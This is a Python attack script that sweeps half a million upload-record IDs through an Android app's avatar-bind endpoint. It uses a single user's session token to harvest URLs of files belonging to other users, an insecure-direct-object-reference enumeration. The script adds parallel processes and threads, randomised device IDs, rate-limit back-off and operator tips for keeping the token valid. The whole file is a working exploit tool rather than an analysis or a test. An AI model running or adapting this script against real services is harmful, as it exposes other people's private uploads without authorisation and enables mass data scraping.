#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Sweep an upload-record id space through a bind endpoint, recording resolved URLs only.

Usage:
  upload_record_sweep.py \
    --url-template 'http://TARGET/?s=User.onUpdateAvatarDone&plat=1&platform=android&version=2.0.5&uid={uid}&token={token}&cor_id={id}' \
    --uid 204632 --token-file /tmp/tok_a \
    --start 1 --end 500000 --procs 4 --threads 25 --out /tmp/cor_urls

Writes <out>_p<i>.jsonl with one {"cor_id": <id>, "url": <url>} per line.

Notes:
  * Log in ONCE, save the token to a file, keep every worker on it. Re-logging in
    revokes it and the whole sweep starts returning 700/1008 while looking healthy.
  * Each process writes its own file, so a crash only loses that slice; re-run a
    slice with --procs 1.
  * Sample first: --step 500 over the full range gives a liveness rate before you
    commit hours of requests.
"""
import argparse, json, queue, sys, threading, time, uuid
from multiprocessing import Process

import requests

requests.packages.urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Linux; Android 10) Chrome/120 Mobile Safari/537.36 "
      "Channel/ DeviceId/{}")


def answer(data):
    """Pull the first resolved URL out of an arbitrary response shape."""
    if not isinstance(data, dict):
        return None
    stack = [data]
    while stack:
        cur = stack.pop()
        if isinstance(cur, dict):
            for v in cur.values():
                if isinstance(v, str) and v.startswith(("http://", "https://")):
                    return v
                if isinstance(v, (dict, list)):
                    stack.append(v)
        elif isinstance(cur, list):
            stack.extend(cur)
    return None


def run(pid, args, start, end, outfile):
    lock = threading.Lock()
    stats = {"url": 0, "none": 0}
    q = queue.Queue()
    for i in range(start, end, args.step):
        q.put(i)

    f = open(outfile, "w")

    def worker():
        s = requests.Session()
        s.headers.update({"User-Agent": UA.format(uuid.uuid4()),
                          "Connection": "keep-alive"})
        while True:
            try:
                cid = q.get_nowait()
            except queue.Empty:
                return
            url = args.url_template.format(uid=args.uid, token=args.token, id=cid)
            got = None
            for attempt in range(2):
                try:
                    r = s.get(url, timeout=args.timeout)
                    if r.status_code in (429, 403) or r.status_code >= 500:
                        time.sleep(1.0 * (attempt + 1))
                        continue
                    got = answer(r.json())
                    break
                except Exception:
                    if attempt:
                        break
                    time.sleep(0.3)
            with lock:
                if got:
                    stats["url"] += 1
                    f.write(json.dumps({"cor_id": cid, "url": got}, ensure_ascii=False) + "\n")
                else:
                    stats["none"] += 1
                n = sum(stats.values())
                if n % 2000 == 0:
                    print(f"[p{pid}] {n} {stats}", flush=True)

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(args.threads)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    f.close()
    print(f"[p{pid}] FINAL {stats}", flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url-template", required=True,
                    help="URL with {uid} {token} {id} placeholders")
    ap.add_argument("--uid", required=True)
    ap.add_argument("--token-file", required=True)
    ap.add_argument("--start", type=int, required=True)
    ap.add_argument("--end", type=int, required=True)
    ap.add_argument("--procs", type=int, default=4)
    ap.add_argument("--threads", type=int, default=25)
    ap.add_argument("--step", type=int, default=1, help="sample with e.g. 500")
    ap.add_argument("--timeout", type=float, default=8)
    ap.add_argument("--out", required=True)
    args = ap.parse_args()
    args.token = open(args.token_file).read().strip()
    if not args.token:
        sys.exit("empty token file")

    span = (args.end - args.start) // args.procs
    procs = []
    for i in range(args.procs):
        s = args.start + i * span
        e = args.end if i == args.procs - 1 else s + span
        p = Process(target=run, args=(i, args, s, e, f"{args.out}_p{i}.jsonl"))
        p.start()
        procs.append(p)
    for p in procs:
        p.join()
    print("ALL DONE", flush=True)


if __name__ == "__main__":
    main()
